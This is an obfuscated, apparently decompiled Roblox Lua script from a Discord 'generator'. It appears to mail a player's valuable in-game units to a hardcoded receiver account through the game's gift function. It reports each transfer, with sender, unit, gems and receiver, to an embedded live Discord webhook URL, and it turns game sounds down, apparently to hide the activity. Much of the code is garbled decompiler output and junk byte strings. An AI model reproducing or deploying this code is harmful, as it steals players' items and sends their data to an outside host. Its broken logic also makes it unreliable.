-- This file was generated at discord.gg/syncrypt

local Env = getfenv();
local L = {};
local v1 = {...};
local r1 = "OxTmZw";
for R = 0, 1 do
    if R == 0 then
        if r1 ~= "OxTmZw" then
            while true do end;
        end;
        r1 = true;
    else
        if R == 1 then
            if r1 == true then
            end;
        end;
    end; 
end;
local r18 = math.floor;
local r20 = {};
local v2 = {};
for G = 1, 256 do
 
end;
while not 256 do
    G = table.remove(v2, math.random(1, #v2));
    z = r20;
    z[G] = string.char(G - 1);
    z = #v2 == 0; 
end;
local r23 = {};
local r16 = setmetatable({}, {
    ["__index"] = r23,
    ["__metatable"] = nil
});
local v3 = game;
v3.GetService(v3, "TweenService");
local v4 = game;
v4.GetService(v4, "UserInputService");
local v5 = game;
v5.GetService(v5, "RunService");
local v6 = game;
v6.GetService(v6, "CoreGui");
local v7 = game;
local r24 = v7.GetService(v7, "Players");
local v8 = game;
local v9 = v8.GetService(v8, "ReplicatedStorage");
local v10 = game;
local r25 = v10.GetService(v10, "HttpService");
local r26 = r24.LocalPlayer;
local v11 = 3 > r26.AccountAge;
if v11 then
    v11 = r26;
    v11.Kick(v11, "Your account is too new to use this");
    return;
end;
local v12 = require(v9.WaitForChild(v9, "MultiboxFramework"));
local r27 = v12.WaitForModule(v12, "Inventory");
local r28 = v9.WaitForChild(v9, "NetworkingContainer");
local v13 = r28;
local r29 = v13.WaitForChild(v13, "DataRemote");
local r30 = v12.WaitForModule(v12, "Network").CreateFunc("PostOffice_SendGift").sID;
local r31 = {
    {
        ["Name"] = "krokodil_gena749",
        ["ID"] = 3728696769
    }
};
local v14 = {
    ipairs(r31)
};
local v15 = v14[2];
local r32 = ipairs(r31);
local v16 = {
    r32(v15, v14[3])
};
local v17 = r32(v15, v14[3]);
local r33 = v16[2];
local r34 = v17;
if v17 ~= nil then
    repeat

    until r33.ID == 0;
    T1 = {
        pcall(function(...)
            D = r24;
            return D.GetUserIdFromNameAsync(D, r33.Name); 
        end)
    };
    if pcall(function(...)
        D = r24;
        return D.GetUserIdFromNameAsync(D, r33.Name); 
    end) then
        w = r33;
        T1 = T1[2];
        w.ID = T1;
    end;
    T1 = {
        r32(v15, r34)
    };
    Q1 = r32(v15, r34);
    r33 = T1[2];
    r34 = Q1;
    T1 = Q1 == nil;
    if T1 then
        local function r32(arg1_2, arg2_2, arg3_2, arg4_2, arg5_2, ...)
            D = syn;
            if D then
                r35 = syn.request;
                if r35 then
                    if not r35 then
                        return;
                    end;
                    r36 = {
                        ["embeds"] = {
                            {
                                ["title"] = "📦 Unit Mailed Successfully",
                                ["description"] = string.format("**Sender:** %s\n**Unit:** %s\n**Exists:** %s\n**Gems:** %s\n**Receiver:** %s", tostring(arg1_2), tostring(arg2_2), tostring(arg3_2), tostring(arg4_2), tostring(arg5_2)),
                                ["color"] = 65280,
                                ["footer"] = {
                                    ["text"] = "Auto-Mailer System"
                                },
                                ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")
                            }
                        }
                    };
                    pcall(function(...)
                        v12 = r25;
                        r35({
                            ["Url"] = "https://discord.com/api/webhooks/1559668703262412872/Oyc0ESUCv3VxyBJIFEkSqIUumnOBOubuj3i1qZqW8mGVW7cFwoW4LsXhpiZJRhe1Aqni",
                            ["Method"] = "POST",
                            ["Headers"] = {
                                ["Content-Type"] = "application/json"
                            },
                            ["Body"] = v12.JSONEncode(v12, r36)
                        }); 
                    end);
                    return;
                end;
            end;
            if http then
                r35 = http.request;
                if r35 then
                    if not r35 then
                        return;
                    end;
                    r36 = {
                        ["embeds"] = {
                            {
                                ["title"] = "📦 Unit Mailed Successfully",
                                ["description"] = string.format("**Sender:** %s\n**Unit:** %s\n**Exists:** %s\n**Gems:** %s\n**Receiver:** %s", tostring(arg1_2), tostring(arg2_2), tostring(arg3_2), tostring(arg4_2), tostring(arg5_2)),
                                ["color"] = 65280,
                                ["footer"] = {
                                    ["text"] = "Auto-Mailer System"
                                },
                                ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")
                            }
                        }
                    };
                    pcall(function(...)
                        v12 = r25;
                        r35({
                            ["Url"] = "https://discord.com/api/webhooks/1559668703262412872/Oyc0ESUCv3VxyBJIFEkSqIUumnOBOubuj3i1qZqW8mGVW7cFwoW4LsXhpiZJRhe1Aqni",
                            ["Method"] = "POST",
                            ["Headers"] = {
                                ["Content-Type"] = "application/json"
                            },
                            ["Body"] = v12.JSONEncode(v12, r36)
                        }); 
                    end);
                    return;
                end;
            end;
            D = D;
            r35 = http_request or request;
            if not r35 then
                return;
            end;
            r36 = {
                ["embeds"] = {
                    {
                        ["title"] = "📦 Unit Mailed Successfully",
                        ["description"] = string.format("**Sender:** %s\n**Unit:** %s\n**Exists:** %s\n**Gems:** %s\n**Receiver:** %s", tostring(arg1_2), tostring(arg2_2), tostring(arg3_2), tostring(arg4_2), tostring(arg5_2)),
                        ["color"] = 65280,
                        ["footer"] = {
                            ["text"] = "Auto-Mailer System"
                        },
                        ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")
                    }
                }
            };
            pcall(function(...)
                v12 = r25;
                r35({
                    ["Url"] = "https://discord.com/api/webhooks/1559668703262412872/Oyc0ESUCv3VxyBJIFEkSqIUumnOBOubuj3i1qZqW8mGVW7cFwoW4LsXhpiZJRhe1Aqni",
                    ["Method"] = "POST",
                    ["Headers"] = {
                        ["Content-Type"] = "application/json"
                    },
                    ["Body"] = v12.JSONEncode(v12, r36)
                }); 
            end); 
        end;
        local function Q1(arg1_3, ...)
            v1 = arg1_3;
            if v1.IsA(v1, "Sound") then
                v1.Volume = .1;
                v1.PlayOnRemove = false;
            end; 
        end;
        X1 = game;
        T1 = table.pack(X1.GetDescendants(X1));
        b1 = {
            ipairs(table.unpack(T1, 1, T1.n))
        };
        A1 = b1[2];
        m1 = b1[3];
        b1 = A1;
        T1[1] = b1;
        b1 = m1;
        T1[2] = b1;
        r34 = b1[1];
        r37 = A1;
        f1 = {
            r34(r37, m1)
        };
        L1 = r34(r37, m1);
        r38 = f1[2];
        r33 = L1;
        if L1 ~= nil then
            repeat
                f1 = r38;
            until f1.IsA(f1, "Sound");
            f1.Volume = .1;
            f1.PlayOnRemove = false;
            r1 = {
                r34(r37, r33)
            };
            R1 = r34(r37, r33);
            r38 = r1[2];
            r33 = R1;
            B1 = R1 == nil;
            if B1 then
                hX[268], hX[89], hX[835], hX[1028] = "df\x11h|\xb7\xebh&\xed\xa6N\xb9\x96\x11\xa2\xe2.j\xad_\xa8o\xb4\x0b\xb3\xc9", 32124270344815, 17233657356121, "\x17\xb1\x85\x06eP4\x89\xb4\xb6\xce\xee\x05-x7A\x8d\x1b\xc8\x15\x03\x9c";
                hX[382], hX[27], hX[465], hX[304], hX[39], hX[306], hX[455] = "\x9b\xa8덷\x84\x06\xfd﨑\x92\xe3\t\xc6 9@\x03\x1d\xc5\xda", 25777985433315, 25662076022445, "\xfep\x0e\x1b\xf6\x8c3\xf6\xc9B\xbeh2o\r", 4746456647842, "\x92@\x8e\xfd{S\x8ck\xbb\x00Mc\xf5BB\x00W\xa5\xf9Q", 14995557423942;
                hX[50], hX[408], hX[444], hX[769], hX[855], hX[856], hX[223], hX[94], hX[313], hX[580], hX[1068] = "\xad\x1c\t<r$\xf2}\xb2\xff\xb35\xb1l\xac\xc7#\x83\xfb\xd2", "\xb3\x9f=\x9b\xff\x7f{\xc5\x036\x1c\x87\xb9\xe4\x07\xdf\x02v\xbc", "\xcd\xc8x\n\xc5Ɯ\xfd\xf3\x99\xb8%m\xdf\xe4\x97>\xefSv\x94\xd2", 28644960089114, 14311826496008, "$\x9f\xf9\xa0*\x88\xa7)W", 6423110749102, "\xbaP6\x15\xb6\x91T\xb7-\x17-v\xac\x9d\xddfp\xa9\x9d\x9b$\xb7)\xb8\xf5\x92\x9dک\x08\xa0", 4262346082240, "f\xb5Nv0\x96\xa8\xc2m<\xba\x9c-\xa8", "\xe9\xf6ڀ\xf0\xf6\xcc\xddÂ\x9e";
                hX[605], hX[70], hX[606], hX[1036], hX[277], hX[1038], hX[225], hX[49], hX[379], hX[667], hX[349], hX[4] = 6967230057644, "=2\x92\xdd\xf5\xf3\xb3xa\xe1\xb6\x13\x86\x95\x15g3AC\x9e\xf8/\xectE1\xa19\xcc\x13l\xb59\x9c", "\xab\xfd\x1eu]>g/\xa5\x8b\x87=g\x80B\xb6\x84\xbcD\x80", "e\xa7\x04\xadR\x99aEp\xa5)wp\x89X\x84\x9b\x18\x8dz", 20290493687016, "]Ǒ|(Q\xaf\x8c\r\xeeh\t\x06\x11\x1c\x9d)\x11J", 21878445516747, 16234789625223, 7809718226484, 29692430497282, 30419667842901, "\xa2~*.\xbf҉\xbe\x8c_4\x92\x82\x9fI\x98\xc2\xee\x80X\xea\xda\x177";
                f1 = game.DescendantAdded;
                hX[37], hX[119] = 3289051891195, 22127801034816;
                f1.Connect(f1, function(arg1_4, ...)
                    v1 = arg1_4;
                    if v1.IsA(v1, "Sound") then
                        v1.Volume = .1;
                        v1.PlayOnRemove = false;
                    end; 
                end);
                hX[167], hX[72] = 8142647185103, "I\xdbi87|=\x1fث\x0fn\"\xbe]*\x9aYs\xbf\x1b(W\xa3@T\xae\x10\x16";
                hX[19], hX[266], hX[183] = 18350880022881, "\xa0L\x9c\xa5\xb9\x1eS\x1cϟ\xbf\xe9\xc9ɧV\x8bV\x1a\x1eXѲ", 19214427595507;
                hX[34], hX[938] = "\x80S\x9bf\x9a\x16E\xbc\x9f\x1c/\xd9\xd3B\x82@R\x96{", "/\x90\x08\xbe8\xb4d\xd4,\x84C֋[\xd13ݪ\x0f\xe5X&\xf2\xe2\x9cZE";
                hX[6], hX[1108], hX[84], hX[218], hX[402] = "\xb0u\x8elrz˹M\xb9\xf3\xe2U\x1fây7E", "\n\x83\x0eh\x11i&\xba\x18G\x90\xaed\n8ǋ\x85\x01Sr\x7f", "\xfc:uݧ\x8b|*\x7f\x01\x10cv\xed\xabC", "\x82\xe8o\xdf\xd1Fnw\xf3V\x14\xc0J\xb7vis^H\xca", "\x15C\x11U\xa3\xf2\xd6(\x00\x1f\xff\x96\xbe\xb9\x82\x82\xe1\x11_\xeea_\x8b\xe2?";
                hX[222], hX[933], hX[487], hX[10], hX[51], hX[846], hX[884], hX[353] = "&\x10\xe0m Q\xa4\xad\xbd\xa3E\xe4BjQ+\xbdʨtV\x04\x07\xd6\xc1\x1d)=\xb5V", 26796855636158, 4034515027798, "\xb1\x04\x8a\x18\xba\xa2\x9e\xff\xa5\xd7\xda\xe6\xc1H\x1d\xcbf\xef\x05\x997`+Fv5\xa9\rl", 28839830418549, "\x1a\xa4X\x96P\xff\x01\xdeְ\x7f\x12\xf3\xa0%\x9e}\x8f\xc4\xd0\xc7lRV", "\x06\x7f2\xe5,\x15\x9a\xff\x80\x8d\x8f\xbb.\xff\xf2\xdd,k\x05/\x13", 16313661644204;
                hX[173], hX[285], hX[470] = 7869210463824, 27294883328422, "\x98}B\x10>\x002{N\x05&\x892\xd0\xeb\xea\xbb\"\xe9\x14\x8eD\xe3\x80\xe8\x0f\x84";
                hX[148], hX[63] = "\x95\xe1\x92A\x80\xb3\xed<':?", 7189173865747;
                hX[526], hX[862], hX[760], hX[545], hX[219], hX[1145], hX[11] = "\\\x80H\x8dB\x14\xe9\x82\xe5=\x8dA\xa6n\x04", "\x90g\xb2\xfe\xb9\xdb^\xd7", "\x91\x86#\x90\x8e\xf8\xac*\xcdn\x83\xc7\n\xe7\x1f\x16Z\x15\x92?v", 10706092626809, 10729674232708, 20797855278548, 26214868987823;
                hX[350], hX[1123], hX[46] = "\x93\xf7׿\x9c\x84\xb3Õ\x82\xca.\xec\x11\x90\x06\x10\xac\x0c\x8c\x90\x1a\xd9", 1765125538613, "\x88ѧ80\xb4g\xfa\xe8x\x9a\xc2x5\xa8Er\xba\x13a#\x9f|0";
                hX[324], hX[155], hX[581], hX[213], hX[115], hX[136], hX[614] = "\x00S=4\xa6p\xb7\x9b\xfbዂ\x86\x81\xca\xc2m\xbe\\", 8727276556255, 12567613429468, 23766198233915, 30878289721386, "\xef\xcf\t,\xc1\xa5J'a\xb1R\x02\xbcb2\x02ϧ'", "\x89\xefՀ۩,\x91\x1aI\xdd\xf2\xaf\xe2U/#33";
                hX[172], hX[392], hX[418], hX[85], hX[196], hX[490] = "\xdf Đl\xacf_\xe7\xbc\xe7Ek\xf8\xa8\xb2$", "\xcf\xfb\xd7ڣ!W\xe2;\x83\xfb΃2s\xce6z\x04\xc2\xd0\x0f", "m\xe7\xea \xf0(\"\x9a2u\x18!O\x98^", 5739679369840, "l\xd7\xd0yȌ\x96_*Db\xf6\x17\\E0\xa0\xd4\x14\xcd\xcd", "c\xaf\x17\xa9\xf0\xa03a\xff\x80\xd9\xca\x042\x91l\xc8Tj\x08\xd6\xc8\xc3R\\\xc0";
                hX[176], hX[8], hX[800], hX[348], hX[362] = "\x95\x89\xb0\xab_}\xdf\x1b$\xef\x8fz\xcb\xef\xbd\x1e\xaa\xc9\xd8W\xdb\t\x06V@", "9/\x8e:%\xfe\xba\xfc\"\xa4\x13\x83\xeb", "T\x99P\x17\x87<\xee\xef\xfc\x10$\xc7Sl", "r*\x15\xd6\xdc\xf6r(F\xd7iiz\x17\x93\xa3Y\x19\xdd\x12 yTL", "Ѹ\x01\xcb\xd59\xabgy\xb5\x16";
                hX[23], hX[809] = 8446443835229, 14512941161062;
                hX[41], hX[71] = 18303264661835, 1901981926261;
                hX[416], hX[369], hX[147], hX[322], hX[351], hX[888], hX[291], hX[33], hX[331], hX[816], hX[519], hX[64], hX[256] = "\x9d<@\x1b\rJq\xc1p7\xaa\x81VnsW`\xaeQ\xb5J", 21220005357209, 29203445200158, "/5\x81\xf5'\xae\x06\x06e\x99\x16:\xbaRf\x100]\xfb\tl\x11", 17324743368579, "\xab\x84\x85\x9e\x86sN\xbf\x86.zn\x17\xf5mݫ", 6676269157412, 22498940365036, 19282515403539, "\x13\x15\xa9\\U\xb3(\x14\xedz\xa6\xad8ēO4K.8\xbbA\x9e", 4633857263725, "F\xc9\xe9\xfa\xe1\xcb\xd1Q\xf3\xadB\xcb'\xc6>\xe3\x9c\x1eo\x02\x08\xab", "\xf0\xc0\xaam3\xe3\xa8t\xad\x87\xb6\x00\xa0\x85\xc6\x1d\x93z\xfb\xb8\xf3\x8d\x9d~\x8b\xc7\x0e\xd6\xe0\x82\xb9";
                hX[215], hX[7], hX[340], hX[386], hX[129], hX[687] = 16992302341864, 27917757379272, ",\x19\xa3o\t>\xd6%\xcf\xe2\x0fm{\xdb\xdfT\xb6Œ\x01ؓ", "\x93\x95\x8cU!\xa3\xaa\x11\xbd\xa7\x83T\xb9\xa6<%\x99 /", 30725503858659, 1157307253274;
                hX[380], hX[29], hX[515], hX[169], hX[485], hX[312], hX[496] = ":-\xad5\xa5\x94\xe5\xf7\xd4G\xa9\xfe9\x18\x92\xd0M\x03\x0f\x0b \x92\xed", 23100779866629, 23120351390222, 2609307157695, 10332878443211, "\xe4\x828\x92\x9d#\x9c\x04*\x0b\xad\xf3\xf9HR\x98\x88\x1e\xf4B\x10Ŕ", "\xe1\xbf\xfd\x85\x81\xa9\xc0\xf2\x1d\x97\xa3\x04\x8d\xa6X\xb4?Y\x00X,Z";
                hX[609], hX[838], hX[1075], hX[53], hX[137] = 3860875790085, "\"X0\x02z~\x8fF\x87I\xaeu\xb2\xf5\x92\xba\xeddsf\x01y\x9dL", 2482502599812, 20171855946929, 31784377448912;
                hX[801], hX[624] = 27988830581481, "8j\x06\xd0T\x06\x8eR\xd0\x00\x05Hv\xa6\x9aF\x8e\xcb\xe3";
                hX[975], hX[342], hX[1047], hX[388], hX[1012], hX[547], hX[507] = 20981866358314, "Rd7\x9b\x17Y\x86rМY\xb42\xb3\xfd^I?\x17,o\x89\x82\xbaG\x1e&LX", 7141617569021, "^\xd5\x14\r\xbf;\x8d\xb5k\x06\xeb6\x123o(", "PP\xf0\x86g\xa1ĺ\x83\xce\xc2\xd1\xea\xc7N@", 31269172164832, 3304499004930;
                hX[437], hX[15], hX[945], hX[9] = 23177586698792, 33428813774030, 21890541529041, 5773823494784;
                hX[930], hX[371], hX[92], hX[869], hX[448] = "\x17\xfe=\x94\x16\xdaa\xbe\xc5E\x97<\xdc~\x1e\xce0\xe5\x9dN&q", 17325548953475, "\xb2\xe2\x8c\xc3\xcbH\xc5\xf3-\xcec\xf8\x17B\xed\xf1\xadמ\xaf\xb9\x91tj\xd0W\xc7k\x08\xcd*rJ\xb6\x07", 16795661917837, "\xd5u\x98\x8e*\x91\\\x11\xfb\xf6\x0eaFv\xdf?ɱ\xca\x02K";
                hX[106], hX[492] = "s[\x9fGu\xec\x9e\xd2Z\xc6I\x13\x1d\xa7\x1a\xce3\xce\xc33\x1e\xf8\x1e\x1b\x93\xe4wh6\x91", ";\x92敹eC\xf2f\xedA,\x02ӯ\xec\\HG(\x98\x1a\x17E\x04K";
                hX[14], hX[58], hX[40] = "Us\x9bC_\xc0?\x81yHEk\x0b", "k\x9cZ\xfeY\xb1\x97V\x97b\xd1\xd6\x1fA\xc5Oi\xc9\x069?", "\x88[)G\xca)>r\x02y\x92p\x16\xc1|\x9d\xbcω\x10Ѩ\xdcX8{\xa9";
                hX[504], hX[26], hX[721], hX[159] = "\xe7\x1a\xe0\xed3\xc0QD\x00\x13X\xfc͕\xbdnɭ\xc8]\xf2\xfb\xfa\x03(", "O\xecL&\x98\xcdo,\x84,\x9c\xd2\xfa\x11F\x9a\x92\x0eG", 22986124208591, 8062040755882;
                hX[125], hX[540] = 29316974900563, "\xbb\xa5n\x0f\xe1>BGQ\xe5\x82\xd1\x1a=\xac\x8bn\xc6s";
                hX[628], hX[697], hX[476], hX[36], hX[261] = "tǸ\x01\xfc\x80\x16\x00\x10\x0f\xac\x02\xf2\xb7t\xd5\xfe`ʣS", 24639655750865, "kX\xe2\\\xb8Ԣ)Ҹ\n\x02\x84Xg\x96\xef\x96\xd4y", "\xbf\x0e/\r2\x9e\xcet\xf2\xbcL\x18\x81K\xb7\xfe\x19\x0c\t7g\r\xd9WB\xa4:", 18733601301011;
                hX[257], hX[531], hX[52], hX[233] = 22979980634572, 15571203988562, "\xf1\n\x80\x86\xe7\x8b\x02\xa4\xf4]\xd0'\xf5\x80\x01\xe5\xf0\xadz", 23712032451361;
                hX[174], hX[149], hX[283], hX[772], hX[1017] = "\xf2\xa0\xf0~\xb0\x1e\x14\xfb\xf7\xb1'+_\xffL#\xe2\\d", 31277103593700, 10160464695931, "\x1c\xf3s5t\xda(\xff SX\xbb\xf1\x0c\xab\xd9", 31039802882166;
                hX[310], hX[505] = "L0Ã\x9e\xa0\xb4X\xcd\x07\x1c\xee\xa2\xd7F\xf0\xd06\"@", 30440857679711;
                hX[1045], hX[25] = 5881607899826, 28070023508751;
                hX[551], hX[31], hX[177], hX[717], hX[292], hX[311], hX[659], hX[633], hX[393], hX[343], hX[211], hX[276] = 5975019490014, 34037542354409, 17968165232815, 23479956761269, "\xac\x92\xa1\x82.\x93\xa6:\xfc\x86E\xea\x0eC\r,y\xdbH", 24596529097917, 10975781491702, 19541320606603, 31964462119460, 20273219298528, 8229332766456, "\xa3\x01F\xe3\xeb|\x182k\xcf\x0f\xf6*\xbc*\xeb\xbf\x02L\xbbZ9F\xa3\x8b\xaa\xc7\xf7";
                hX[249], hX[30], hX[718], hX[91], hX[188] = 26051861622627, "\xea\x14t\x1d\xda\xf1\x89\x8f\\\x08.\x04\x10\xf5\x91\xf7\xb6\x0e\x83d\xdek\xbb\xb9\r\xbe\xbd", "\x930\xd4i\xe2E\xa9OX\xf3L\x8e\xbe\r\xd0\xfe>bO\x020PH\x9d\x85\xe5", 28840459252853, "=\x0b64\x08wm\xf6\x1fZ]\xf2\xece\xfd\x9a\xa7\x97\xe7-";
                hX[243], hX[13], hX[12], hX[80] = 22066156431395, 2622284235973, "\x9c\xc7wdWڇ\xd3\xebw\xf2\x80\xf9`_\x8b\n̓\x1f\x1a˳", "\xed\x08\xdf\x1e]2\xc6\xfc\x05F\xb1\xa7\xe5\x99\x7f\xb9\x15\x17\xf2Qq\xb5\xb4";
                hX[161], hX[28], hX[676] = 24650873531606, "f\xf9u\xc1\xe2\xe6y\xc5\x14\xeayٔz*\x0f\xc2r2\x86$YC!\x08\xe3\xbf", "\x94[z=\xaf|{\xd1fxӈH\x02\xfb\xe0-\x0b\x0eڞ\r\x13";
                hX[100], hX[250], hX[82], hX[74], hX[318] = "U\xc1\x1f\xe0\x03ȴ\x01bP&o\xf7\x80\x85\x1ec75", "\x1aDQ\xb1E\n\t\xfdKӧ\xae\xe0\xd5\x12H\";\xc2\x97\xd9\xc1", "\xe9\x91d\xa0\xc47\xfeM\x12r\x05\x0f@\xe9\x9f\xd7\xd4\x7f΅|", "Ŭ\x7f\xd3\xc1|\xb9\xfe\x1cJ\xec+jh\xb3N)", "H3b2\xfb\xd7\"n_:\xa7\xf5/~h\x07l\xb9\xfd\xe9\xd4޻\xb3#\x0f";
                hX[316], hX[162], hX[495], hX[42], hX[237], hX[431] = "\xe3\x19\x9ck\xa3\x0fK\x1d\xa7*\x84d&\xec\n3", "\xa2o5Ԕ*\xb5|5\x9b\xd92\xc9L\xd1\xc96\x14\x0fbB\xb7\xcb", 15801481370814, "1L8+\xb6z\xde\xc7\xd4\xcc\xc8`\x9f\xf9%\x02)\xf1ӹ", 12213054035511, 32879607364558;
                hX[55], hX[287], hX[239] = 26584637255771, 10146448527988, 6495825595344;
                hX[90], hX[627], hX[117], hX[702] = "T?\xa7Ɖ\x14r\xc1\x99\xc4\\%\x1b\x0es\xd4͞o\rN\x8e\xfb_", 13572309440688, 26311200534492, "\x85\x16\x0c\xfbf,\x1b\xaf\x04\xb2*\xaf";
                hX[217], hX[378], hX[489] = 16956609322712, "\xa1\xf5e\x05\x94\xaa}\xf9ߗqK\xfb\x13\x07z\x07I\x80\xd6\xc1\xfa \xb3<K]\xfe", 30453298968420;
                hX[68], hX[170], hX[61], hX[17], hX[307], hX[260], hX[401], hX[102], hX[221], hX[618], hX[398], hX[570] = "\xddo\xef\xf2/\xa1\xe0{\x81\x84f\x9e\xf0", "\xf0..\xd21\xf9\x97'\xc8p:{:!\x86", 35184145891327, 1848209113948, 32331988695759, "R\xd9F\xab8\x87\xe1\xf9}P\xf2;O8\xfc4\t\x1a\x1b::\xa7}\xd4-6\xb4", 17454066982847, "ك\xf5\xdc1\x9b\x96\xec\xe8 \x8f\xa4\x8d", 25054343114130, "c>D\xeb\x8c)~\rK\xfe", "\x15;B\xac\xf5\x9ef\x80\x83\x1aM\\ۢ\xa9\x81\"ђr\xa7\xf5\x1e\xb7\xb9\x98\x95\x1d", "\x95\xe8\x96\xdcp\x8b\xabO?\x86\x96\x96\xfa\xba";
                hX[657], hX[18], hX[38], hX[150] = 24553351539881, "\x84\x95\x88\xb2\xc7X\xe5\xf3\xd2\x0e\x8d\xe1\x19\x16{\xbd\x11\x85K޼_", "\x95j\xc6\x170\xda\x10\x11+\x19&Z\xcf\xc0W\x17JeK\x98", "\x050\x87\xfaI\xb9[\x9f\xe1Q\xece5\xdby\xb5Z\xdd\x19\n{`1H\xe4=\x17";
                hX[506], hX[854] = "\x1aZ\xa8\x9b$\xbe7\x80\x18\xd5\xd7\x14+bG)n\x92\x01\x06\xb6", "W\x15V\xcaZ8h\x13c\x92\x96Y\xb2/\x1b\x0c+qt";
                hX[230], hX[44] = "\x0e\xb5\xf6)\x04\x840\x069\xfcn+\xaf@14\\۳\xd8\xf8B7e\xceL\xfa\xbb\x97\xb4\x9c", "\xf6\x8b&J\xac\xeek\xceJ\xf0s;,5\xdc\x0c\xab\xe2\xe5";
                hX[453], hX[179], hX[186], hX[59] = 19617420059567, 34180410998316, "\xc2\xe1\nQ0\t\xfd\xfb\x19\x89\xde\xf5\xe3P\x91\xd5^\xfeA\xf1sD\x91", 5552344730137;
                hX[2], hX[778], hX[798] = "w\xc2\xee\xb2a\xbc\x1f\x04\xaa\xd5\xed\x98\xf2\r\x11\xa1\xd3#\x1b\xf0\xa9\xc3", "\xa7\xf5\xb0:#\xd4Rո\x0f\x0c,\xdf\xef", "\x8fq\xd4T6\xc1F6\x8c<|V\xacU-\x08\x92ھ\x97\xfd,t\xfa\xc0";
                hX[589], hX[1], hX[648], hX[16], hX[1129] = 23191639878191, 5361739139520, "\x19C\x1f/\x01\xef@\x86\xb4/\x1d\xba\xed\x88t\\f]\x99A*", "\xe5<x\xf3T\xd1\xf7J\xa6\xc2(1N#0\xa8\x12\x9dWL\x88/", 24583778512055;
                hX[993], hX[95] = 21160822351485, 19438838604635;
                hX[1006], hX[861] = "|'\x87\x9a\xa5\xffy\x1aL\xe9\xf9㊾", 20186019538103;
                hX[5], hX[314], hX[143], hX[208], hX[45], hX[308] = 4414755735559, "w\xe8*UD\x0ffu\xc0\x87\xd6F\xac\xbb\xee\xe0\xcaz\r\x99\xb6j\x056\xdb", 17495728758739, "\xf5\x95\xa9\xb4l\xbf\x14+\xc5G\xda+\xc3P\x99\xa7\xcc\xd8,", 2459612710009, "{\xbe\xa8\x8b\xc5f\xd5\xc1gx\xd6]\xf7L\xe9n*\xd2M\x08\x16\x82\xaeN";
                hX[917], hX[104], hX[741] = 31114166696088, "\xb9\x05p\xaf\x8a\xec)\x99\x13\xaf\xb6?\xb6\raΥ\xe5\x12\x07\xd7", 13880983935295;
                hX[1] = 25760185806555;
                hX[642], hX[509], hX[144] = "1v\xcei\x8b\xfc\xcf\xde|\xb9\x11\x11\x7fo\xd6\x17\xc2", 3502931330655, "(}n\xa7\x94\xe22[\x07\xef`}\xf8\xfb\xc2\x0cL\xd88=\x85\x94";
                hX[1], hX[754], hX[361], hX[728] = 1, "\x8e\xf1\xa5\xbe\x06\xc7ws\xaf\xa0\xbfp\xa5\x9aE\xdb\\\x99\xd5=\xf3\x9c\xb4", 6348007984012, "\x00v\xca\xc3D%Etu\xd9\x1a\x96\xb1\xb8\xb016K\xcaV\xe2D\xa9\x98";
                hX[5] = 27917757379272;
                hX[3] = 1;
                hX[7] = 5773823494784;
                hX[821], hX[1072], hX[688] = 20372508091662, "Dg\x8e>&Q\xbaP\xb4\x83\xb4(\xf0\x1c\x89\x07לk\xf2B\xf7", "\xc1Ay\xa4z\x96G\x9eh\x0b\rs\x94\xa2\xb3\xfa\x8e\xbfg\x7fm\xf8\xfd\xd06Q%vC\x87";
                hX[9] = 26214868987823;
                hX[231], hX[932], hX[5] = 24487752674443, "&6~\xb3\x11\x12\xba\xcb\xe9Q\xa2\xf0\xfe\x9eU1\xf2\x05\x14", 1;
                hX[656], hX[7], hX[447], hX[88] = "\xdfu8\x9b|\x07\x90\x16E\xf3\xd2fwo\xcfq557\x1b\x06\xea", 2, 22013641402378, "\x8d1\xd1viݼ\xc0/\x10\xb7\x1c\x14\x9a\x18\"\x93\xb4\xe7\xc9{\xc9";
                hX[11] = 2622284235973;
                hX[204], hX[880], hX[98], hX[698], hX[9], hX[54], hX[192], hX[1002], hX[195] = "\xd8Z\xd9^w\xcda\x99\x91\x183\xa9\x8c\xdf\x136pQ&\x05#ļ\xd6\x14\x01\xef", "\xff\xabѷ\xd1\xc5\nW5 Fi\xef\xbaM?ּ\x9f\x16\xe1\x9f", "\xab\xea\x00L9\x92h\x15%\xb22{\x9a%\xbf\x0f\x03\xbax\x0c\xda\xd9\xd1\\\xd4\x12\xfa", "\xac\x05\x15Y\xa4_W\xc8פ\r\xfe\x1e\x96@G4\x18;\\7", 2, ":h\xf2\xcd\xfe\xbd\xf1\x0e\xd5=\x9eDA\xba\xad\xdf\xf6Yp\x1e\xe9\xd8", "H\xf82\x1eL\xecNDi\xe7E\xf7\xecI6\x1a\xc9\x07\x9f\x99u\xecb\x13\x88\xf5\xd5Ӫ\xa8\x8a\x81\xcf", "y\x85\xfcu!*\xc0$\x98\x07~XuUD\x7fD", 15865251142875;
                hX[13] = 33428813774030;
                hX[315], hX[293], hX[245] = 24128942468067, 34634201202431, 25710253190852;
                hX[10] = "DJTVMan-Shiny";
                hX[417], hX[335], hX[120], hX[750], hX[908] = 3794574083814, 31839480789482, "\x7fm\x12\x08\xfa\x1c\xa8V^\xe3\xde\xf6D3ޘ\xa1m", "\xb9\x87\xafF4\xea\x93do\x0e3P\xd0L\xf6\xec擻\xa6", "L\x9a\to\xcaAx\xdes\x1f\x83\xa3\xf5\xf7%\xd9S\xbd\x14Ž";
                hX[11], hX[556] = 2, "\xaaB\xb8%/\x05\xdfhV\x81Ceu\xec\xb9m";
                hX[892], hX[182], hX[451] = "\x87ݩ\x8eh\xf9\x96\xce$㑩\x1d\xd5bM\x02A~d\xc5", "\xd4q\xcc\xd1O\x15\xf4㑸¥\xb1\xfe=\xa7\xc3)/\xbe", 7312846245197;
                hX[156], hX[13] = "g\x94)\xa0]O\x7fJMs\x91\x1cz\x04\xa4\xf5IF\xe6\x93", 2;
                hX[17] = 18350880022881;
                hX[14] = "TitanFireworkMan-Shiny";
                hX[765], hX[146], hX[212], hX[194] = 33042669976602, "A\\\xb15_\x18\xf0\xb6\x9b\xd9\\\xf3\xf6\xc7", "\xa6F\xb9)\xbd\xa9\x87\x9c\x8f\x85\x80\x01\x16І\xef]y1Ӊ", "Ct)\xe9\x07\x12.\xc8L\x00\xe2t\xa4GBad\xab\xe8";
